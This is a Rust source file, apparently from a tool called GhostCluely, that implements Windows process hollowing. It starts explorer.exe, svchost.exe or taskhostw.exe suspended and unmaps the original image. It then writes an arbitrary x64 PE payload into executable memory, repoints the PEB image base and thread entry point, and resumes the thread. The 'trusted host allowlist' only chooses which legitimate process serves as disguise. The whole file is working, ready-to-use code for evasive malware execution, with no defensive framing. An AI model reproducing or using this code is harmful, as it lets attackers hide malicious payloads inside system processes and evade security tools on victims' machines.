use crate::ghost::error::GhostError;

/// Living system processes that the GhostCluely target selector is allowed to host.
pub const DEFAULT_HOST_TARGETS: [&str; 3] = ["explorer.exe", "svchost.exe", "taskhostw.exe"];

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HostProcess {
    pub pid: u32,
    pub name: String,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HollowReport {
    pub pid: u32,
    pub tid: u32,
    pub target: String,
    pub base: usize,
    pub entry: usize,
    pub image_size: usize,
}

/// Validates a caller request against the trusted host allowlist and normalizes the case.
pub fn normalize_target(requested: Option<&str>) -> Result<String, GhostError> {
    match requested {
        None => Ok(DEFAULT_HOST_TARGETS[0].to_string()),
        Some(raw) => {
            let trimmed = raw.trim();
            if trimmed.is_empty() {
                return Err(GhostError::invalid("target process name is empty"));
            }
            if trimmed.contains(['/', '\\']) {
                return Err(GhostError::invalid(
                    "target process must be a bare executable name, not a path",
                ));
            }
            let lower = trimmed.to_ascii_lowercase();
            if !lower.ends_with(".exe") {
                return Err(GhostError::invalid("target process must end with .exe"));
            }
            if !DEFAULT_HOST_TARGETS.iter().any(|allowed| *allowed == lower) {
                return Err(GhostError::invalid(format!(
                    "target `{trimmed}` is not in the trusted host allowlist ({})",
                    DEFAULT_HOST_TARGETS.join(", ")
                )));
            }
            Ok(lower)
        }
    }
}

/// Picks a trusted running host from `running`, preferring the requested name when supplied.
pub fn choose_host(
    requested: Option<&str>,
    running: &[(u32, String)],
) -> Result<(u32, String), GhostError> {
    let wanted = normalize_target(requested)?;
    let candidates: Vec<&str> = if requested.is_some() {
        vec![wanted.as_str()]
    } else {
        DEFAULT_HOST_TARGETS.to_vec()
    };
    for &candidate in &candidates {
        if let Some((pid, name)) = running
            .iter()
            .find(|(_, name)| name.eq_ignore_ascii_case(candidate))
        {
            return Ok((*pid, name.clone()));
        }
    }
    Err(GhostError::os(format!(
        "no trusted host process is running (looked for {})",
        candidates.join(", ")
    )))
}

/// Enumerates running instances of the trusted host processes on the current machine.
#[cfg(target_os = "windows")]
pub fn list_host_processes() -> Result<Vec<HostProcess>, GhostError> {
    platform::list_host_processes()
}

#[cfg(not(target_os = "windows"))]
pub fn list_host_processes() -> Result<Vec<HostProcess>, GhostError> {
    Err(GhostError::unsupported(
        "process enumeration is only available on Windows",
    ))
}

/// Hollows a trusted host process and replaces its image with `payload`.
///
/// The target is created suspended with `CreateProcessW`, unmapped with
/// `NtUnmapViewOfSection`, loaded with relocations and imports resolved, its PEB
/// image base updated, the entry point written into the thread context and resumed.
#[cfg(target_os = "windows")]
pub fn hollow_process(payload: &[u8], target: Option<&str>) -> Result<HollowReport, GhostError> {
    platform::hollow_process(payload, target)
}

#[cfg(not(target_os = "windows"))]
pub fn hollow_process(payload: &[u8], target: Option<&str>) -> Result<HollowReport, GhostError> {
    let _ = (payload, target);
    Err(GhostError::unsupported(
        "process hollowing is only available on Windows",
    ))
}

#[cfg(target_os = "windows")]
mod platform {
    use super::*;
    use crate::ghost::loader::{prepare_image, resolve_imports, section_protection};
    use crate::ghost::pe::PeInfo;
    use std::ffi::c_void;

    type Handle = isize;
    const INVALID_HANDLE_VALUE: Handle = -1;
    const TH32CS_SNAPPROCESS: u32 = 0x0000_0002;
    const PROCESS_QUERY_LIMITED_INFORMATION: u32 = 0x1000;
    const CREATE_SUSPENDED: u32 = 0x0000_0004;
    const MEM_COMMIT: u32 = 0x0000_1000;
    const MEM_RESERVE: u32 = 0x0000_2000;
    const PAGE_EXECUTE_READWRITE: u32 = 0x40;
    const CONTEXT_CONTROL: u32 = 0x0010_0001;
    const PROCESS_BASIC_INFORMATION_CLASS: u32 = 0;
    const PEB_IMAGE_BASE_OFFSET: usize = 0x10;

    #[repr(C)]
    #[allow(dead_code)]
    struct ProcessEntry32W {
        dw_size: u32,
        cnt_usage: u32,
        th32_process_id: u32,
        th32_default_heap_id: usize,
        th32_module_id: u32,
        cnt_threads: u32,
        th32_parent_process_id: u32,
        pc_pri_class_base: i32,
        dw_flags: u32,
        sz_exe_file: [u16; 260],
    }

    #[repr(C)]
    #[allow(dead_code)]
    struct StartupInfoW {
        cb: u32,
        lp_reserved: *mut u16,
        lp_desktop: *mut u16,
        lp_title: *mut u16,
        dw_x: u32,
        dw_y: u32,
        dw_x_size: u32,
        dw_y_size: u32,
        dw_x_count_chars: u32,
        dw_y_count_chars: u32,
        dw_fill_attribute: u32,
        dw_flags: u32,
        w_show_window: u16,
        cb_reserved2: u16,
        lp_reserved2: *mut u8,
        h_std_input: Handle,
        h_std_output: Handle,
        h_std_error: Handle,
    }

    #[repr(C)]
    struct ProcessInformation {
        h_process: Handle,
        h_thread: Handle,
        dw_process_id: u32,
        dw_thread_id: u32,
    }

    #[repr(C)]
    #[allow(dead_code)]
    struct ProcessBasicInformation {
        exit_status: isize,
        peb_base_address: usize,
        affinity_mask: usize,
        base_priority: isize,
        unique_process_id: usize,
        inherited_from_unique_process_id: usize,
    }

    /// x64 `CONTEXT` prefix through `Rip`, followed by the opaque floating-point/vector state.
    #[repr(C, align(16))]
    #[allow(dead_code)]
    struct ThreadContext {
        p1_home: u64,
        p2_home: u64,
        p3_home: u64,
        p4_home: u64,
        p5_home: u64,
        p6_home: u64,
        context_flags: u32,
        mx_csr: u32,
        seg_cs: u16,
        seg_ds: u16,
        seg_es: u16,
        seg_fs: u16,
        seg_gs: u16,
        seg_ss: u16,
        eflags: u32,
        dr0: u64,
        dr1: u64,
        dr2: u64,
        dr3: u64,
        dr6: u64,
        dr7: u64,
        rax: u64,
        rcx: u64,
        rdx: u64,
        rbx: u64,
        rsp: u64,
        rbp: u64,
        rsi: u64,
        rdi: u64,
        r8: u64,
        r9: u64,
        r10: u64,
        r11: u64,
        r12: u64,
        r13: u64,
        r14: u64,
        r15: u64,
        rip: u64,
        rest: [u8; 976],
    }

    const _: () = assert!(core::mem::offset_of!(ThreadContext, rip) == 248);
    const _: () = assert!(core::mem::size_of::<ThreadContext>() == 1232);

    #[link(name = "kernel32")]
    unsafe extern "system" {
        fn CreateToolhelp32Snapshot(flags: u32, process_id: u32) -> Handle;
        fn Process32FirstW(snapshot: Handle, entry: *mut ProcessEntry32W) -> i32;
        fn Process32NextW(snapshot: Handle, entry: *mut ProcessEntry32W) -> i32;
        fn CloseHandle(handle: Handle) -> i32;
        fn OpenProcess(access: u32, inherit: i32, process_id: u32) -> Handle;
        fn QueryFullProcessImageNameW(
            process: Handle,
            flags: u32,
            exe_name: *mut u16,
            size: *mut u32,
        ) -> i32;
        fn CreateProcessW(
            application_name: *const u16,
            command_line: *mut u16,
            process_attributes: *mut c_void,
            thread_attributes: *mut c_void,
            inherit_handles: i32,
            creation_flags: u32,
            environment: *mut c_void,
            current_directory: *const u16,
            startup_info: *mut StartupInfoW,
            process_info: *mut ProcessInformation,
        ) -> i32;
        fn ResumeThread(thread: Handle) -> u32;
        fn TerminateProcess(process: Handle, exit_code: u32) -> i32;
        fn ReadProcessMemory(
            process: Handle,
            base: *const c_void,
            buffer: *mut c_void,
            size: usize,
            read: *mut usize,
        ) -> i32;
        fn WriteProcessMemory(
            process: Handle,
            base: *mut c_void,
            buffer: *const c_void,
            size: usize,
            written: *mut usize,
        ) -> i32;
        fn VirtualAllocEx(
            process: Handle,
            address: *mut c_void,
            size: usize,
            alloc_type: u32,
            protect: u32,
        ) -> *mut c_void;
        fn VirtualProtectEx(
            process: Handle,
            address: *mut c_void,
            size: usize,
            new_protect: u32,
            old_protect: *mut u32,
        ) -> i32;
        fn GetThreadContext(thread: Handle, context: *mut ThreadContext) -> i32;
        fn SetThreadContext(thread: Handle, context: *const ThreadContext) -> i32;
        fn GetModuleHandleW(name: *const u16) -> isize;
        fn GetProcAddress(module: isize, name: *const u8) -> *const c_void;
        fn GetLastError() -> u32;
    }

    type NtQueryInformationProcessFn =
        unsafe extern "system" fn(Handle, u32, *mut c_void, u32, *mut u32) -> i32;
    type NtUnmapViewOfSectionFn = unsafe extern "system" fn(Handle, *mut c_void) -> i32;

    fn last_error() -> u32 {
        unsafe { GetLastError() }
    }

    fn ntdll_proc(name: &[u8]) -> Result<*const c_void, GhostError> {
        let ntdll: Vec<u16> = "ntdll.dll"
            .encode_utf16()
            .chain(std::iter::once(0))
            .collect();
        let module = unsafe { GetModuleHandleW(ntdll.as_ptr()) };
        if module == 0 {
            return Err(GhostError::os(format!(
                "GetModuleHandleW(ntdll.dll) failed (Win32 error {})",
                last_error()
            )));
        }
        let address = unsafe { GetProcAddress(module, name.as_ptr()) };
        if address.is_null() {
            let printable = String::from_utf8_lossy(&name[..name.len().saturating_sub(1)]);
            return Err(GhostError::os(format!(
                "GetProcAddress(ntdll!{printable}) failed (Win32 error {})",
                last_error()
            )));
        }
        Ok(address)
    }

    fn list_processes() -> Result<Vec<HostProcess>, GhostError> {
        let snapshot = unsafe { CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0) };
        if snapshot == INVALID_HANDLE_VALUE || snapshot == 0 {
            return Err(GhostError::os(format!(
                "CreateToolhelp32Snapshot failed (Win32 error {})",
                last_error()
            )));
        }
        let mut entry: ProcessEntry32W = unsafe { std::mem::zeroed() };
        entry.dw_size = std::mem::size_of::<ProcessEntry32W>() as u32;
        let mut processes = Vec::new();
        if unsafe { Process32FirstW(snapshot, &mut entry) } != 0 {
            loop {
                let end = entry
                    .sz_exe_file
                    .iter()
                    .position(|&c| c == 0)
                    .unwrap_or(entry.sz_exe_file.len());
                processes.push(HostProcess {
                    pid: entry.th32_process_id,
                    name: String::from_utf16_lossy(&entry.sz_exe_file[..end]),
                });
                if unsafe { Process32NextW(snapshot, &mut entry) } == 0 {
                    break;
                }
            }
        }
        unsafe {
            let _ = CloseHandle(snapshot);
        }
        Ok(processes)
    }

    pub fn list_host_processes() -> Result<Vec<HostProcess>, GhostError> {
        let all = list_processes()?;
        let mut hosts = Vec::new();
        for candidate in DEFAULT_HOST_TARGETS {
            for process in &all {
                if process.name.eq_ignore_ascii_case(candidate) {
                    hosts.push(process.clone());
                }
            }
        }
        Ok(hosts)
    }

    fn process_image_path(pid: u32) -> Result<Vec<u16>, GhostError> {
        let process = unsafe { OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, 0, pid) };
        if process == 0 || process == INVALID_HANDLE_VALUE {
            return Err(GhostError::os(format!(
                "OpenProcess({pid}) for path query failed (Win32 error {})",
                last_error()
            )));
        }
        let mut buffer = vec![0u16; 32_768];
        let mut length = buffer.len() as u32;
        let ok =
            unsafe { QueryFullProcessImageNameW(process, 0, buffer.as_mut_ptr(), &mut length) };
        unsafe {
            let _ = CloseHandle(process);
        }
        if ok == 0 {
            return Err(GhostError::os(format!(
                "QueryFullProcessImageNameW({pid}) failed (Win32 error {})",
                last_error()
            )));
        }
        buffer.truncate(length as usize);
        if buffer.last().copied() != Some(0) {
            buffer.push(0);
        }
        Ok(buffer)
    }

    fn run_hollow(
        process_info: &ProcessInformation,
        payload: &[u8],
        info: &PeInfo,
        target_name: &str,
    ) -> Result<HollowReport, GhostError> {
        let query_ptr = ntdll_proc(b"NtQueryInformationProcess\0")?;
        let unmap_ptr = ntdll_proc(b"NtUnmapViewOfSection\0")?;
        let nt_query: NtQueryInformationProcessFn = unsafe { std::mem::transmute(query_ptr) };
        let nt_unmap: NtUnmapViewOfSectionFn = unsafe { std::mem::transmute(unmap_ptr) };

        let mut pbi: ProcessBasicInformation = unsafe { std::mem::zeroed() };
        let status = unsafe {
            nt_query(
                process_info.h_process,
                PROCESS_BASIC_INFORMATION_CLASS,
                &mut pbi as *mut ProcessBasicInformation as *mut c_void,
                std::mem::size_of::<ProcessBasicInformation>() as u32,
                std::ptr::null_mut(),
            )
        };
        if status < 0 {
            return Err(GhostError::os(format!(
                "NtQueryInformationProcess failed (NTSTATUS 0x{:08x})",
                status as u32
            )));
        }
        if pbi.peb_base_address == 0 {
            return Err(GhostError::os("target PEB address is null"));
        }

        let mut read = 0usize;
        let mut old_base: u64 = 0;
        let ok = unsafe {
            ReadProcessMemory(
                process_info.h_process,
                (pbi.peb_base_address + PEB_IMAGE_BASE_OFFSET) as *const c_void,
                &mut old_base as *mut u64 as *mut c_void,
                8,
                &mut read,
            )
        };
        if ok == 0 || read != 8 {
            return Err(GhostError::os(format!(
                "ReadProcessMemory(PEB.ImageBase) failed (Win32 error {})",
                last_error()
            )));
        }

        if old_base != 0 {
            let status = unsafe { nt_unmap(process_info.h_process, old_base as *mut c_void) };
            if status < 0 {
                return Err(GhostError::os(format!(
                    "NtUnmapViewOfSection(0x{old_base:x}) failed (NTSTATUS 0x{:08x})",
                    status as u32
                )));
            }
        }

        let image_size = info.size_of_image as usize;
        let mut base_ptr = unsafe {
            VirtualAllocEx(
                process_info.h_process,
                old_base as *mut c_void,
                image_size,
                MEM_COMMIT | MEM_RESERVE,
                PAGE_EXECUTE_READWRITE,
            )
        };
        if base_ptr.is_null() {
            base_ptr = unsafe {
                VirtualAllocEx(
                    process_info.h_process,
                    std::ptr::null_mut(),
                    image_size,
                    MEM_COMMIT | MEM_RESERVE,
                    PAGE_EXECUTE_READWRITE,
                )
            };
        }
        if base_ptr.is_null() {
            return Err(GhostError::os(format!(
                "VirtualAllocEx({image_size}) failed (Win32 error {})",
                last_error()
            )));
        }
        let new_base = base_ptr as usize as u64;
        let mut prepared = prepare_image(payload, new_base)?;
        resolve_imports(&mut prepared.image, &prepared.imports)?;

        let mut written = 0usize;
        let ok = unsafe {
            WriteProcessMemory(
                process_info.h_process,
                base_ptr,
                prepared.image.as_ptr() as *const c_void,
                prepared.image.len(),
                &mut written,
            )
        };
        if ok == 0 || written != prepared.image.len() {
            return Err(GhostError::os(format!(
                "WriteProcessMemory(image) failed (Win32 error {})",
                last_error()
            )));
        }

        for section in &prepared.info.sections {
            let va = section.virtual_address as usize;
            if va >= image_size {
                continue;
            }
            let len = section.virtual_size.max(section.size_of_raw_data) as usize;
            if len == 0 {
                continue;
            }
            let region = len.min(image_size - va);
            let mut old_protect = 0u32;
            unsafe {
                let _ = VirtualProtectEx(
                    process_info.h_process,
                    (base_ptr as *mut u8).add(va) as *mut c_void,
                    region,
                    section_protection(section),
                    &mut old_protect,
                );
            }
        }

        let mut written = 0usize;
        let ok = unsafe {
            WriteProcessMemory(
                process_info.h_process,
                (pbi.peb_base_address + PEB_IMAGE_BASE_OFFSET) as *mut c_void,
                &new_base as *const u64 as *const c_void,
                8,
                &mut written,
            )
        };
        if ok == 0 || written != 8 {
            return Err(GhostError::os(format!(
                "WriteProcessMemory(PEB.ImageBase) failed (Win32 error {})",
                last_error()
            )));
        }

        let mut context: ThreadContext = unsafe { std::mem::zeroed() };
        context.context_flags = CONTEXT_CONTROL;
        let ok = unsafe { GetThreadContext(process_info.h_thread, &mut context) };
        if ok == 0 {
            return Err(GhostError::os(format!(
                "GetThreadContext failed (Win32 error {})",
                last_error()
            )));
        }
        context.rip = new_base + u64::from(prepared.info.address_of_entry_point);
        let ok = unsafe { SetThreadContext(process_info.h_thread, &context) };
        if ok == 0 {
            return Err(GhostError::os(format!(
                "SetThreadContext failed (Win32 error {})",
                last_error()
            )));
        }

        let resumed = unsafe { ResumeThread(process_info.h_thread) };
        if resumed == u32::MAX {
            return Err(GhostError::os(format!(
                "ResumeThread failed (Win32 error {})",
                last_error()
            )));
        }

        Ok(HollowReport {
            pid: process_info.dw_process_id,
            tid: process_info.dw_thread_id,
            target: target_name.to_string(),
            base: new_base as usize,
            entry: context.rip as usize,
            image_size,
        })
    }

    pub fn hollow_process(
        payload: &[u8],
        target: Option<&str>,
    ) -> Result<HollowReport, GhostError> {
        let info = PeInfo::parse(payload).map_err(|e| GhostError::Pe(e.to_string()))?;
        if !info.is_x64() {
            return Err(GhostError::Unsupported(format!(
                "process hollowing supports x64 PE32+ payloads only (machine 0x{:04x})",
                info.machine
            )));
        }
        let running = list_host_processes()?;
        let pairs: Vec<(u32, String)> = running
            .iter()
            .map(|process| (process.pid, process.name.clone()))
            .collect();
        let (target_pid, target_name) = choose_host(target, &pairs)?;
        let path = process_image_path(target_pid)?;
        let mut command_line: Vec<u16> = Vec::with_capacity(path.len() + 2);
        command_line.push(u16::from(b'"'));
        for &unit in &path {
            if unit != 0 {
                command_line.push(unit);
            }
        }
        command_line.push(u16::from(b'"'));
        command_line.push(0);

        let mut startup: StartupInfoW = unsafe { std::mem::zeroed() };
        startup.cb = std::mem::size_of::<StartupInfoW>() as u32;
        let mut process_info: ProcessInformation = unsafe { std::mem::zeroed() };
        let created = unsafe {
            CreateProcessW(
                path.as_ptr(),
                command_line.as_mut_ptr(),
                std::ptr::null_mut(),
                std::ptr::null_mut(),
                0,
                CREATE_SUSPENDED,
                std::ptr::null_mut(),
                std::ptr::null(),
                &mut startup,
                &mut process_info,
            )
        };
        if created == 0 {
            return Err(GhostError::os(format!(
                "CreateProcessW({target_name}) failed (Win32 error {})",
                last_error()
            )));
        }

        match run_hollow(&process_info, payload, &info, &target_name) {
            Ok(report) => {
                unsafe {
                    let _ = CloseHandle(process_info.h_thread);
                    let _ = CloseHandle(process_info.h_process);
                }
                Ok(report)
            }
            Err(err) => {
                unsafe {
                    let _ = TerminateProcess(process_info.h_process, 1);
                    let _ = CloseHandle(process_info.h_thread);
                    let _ = CloseHandle(process_info.h_process);
                }
                Err(err)
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn target_validation_uses_allowlist() {
        assert_eq!(normalize_target(None).unwrap(), "explorer.exe");
        assert_eq!(
            normalize_target(Some("SVCHOST.EXE")).unwrap(),
            "svchost.exe"
        );
        assert!(normalize_target(Some("cmd.exe")).is_err());
        assert!(normalize_target(Some(r"C:\Windows\explorer.exe")).is_err());
        assert!(normalize_target(Some("")).is_err());
    }

    #[test]
    fn choose_host_prefers_running_default() {
        let running = vec![
            (101u32, "svchost.exe".to_string()),
            (202u32, "explorer.exe".to_string()),
        ];
        assert_eq!(
            choose_host(None, &running).unwrap(),
            (202, "explorer.exe".to_string())
        );
        assert_eq!(
            choose_host(Some("svchost.exe"), &running).unwrap(),
            (101, "svchost.exe".to_string())
        );
        assert!(choose_host(Some("taskhostw.exe"), &running).is_err());
    }
}
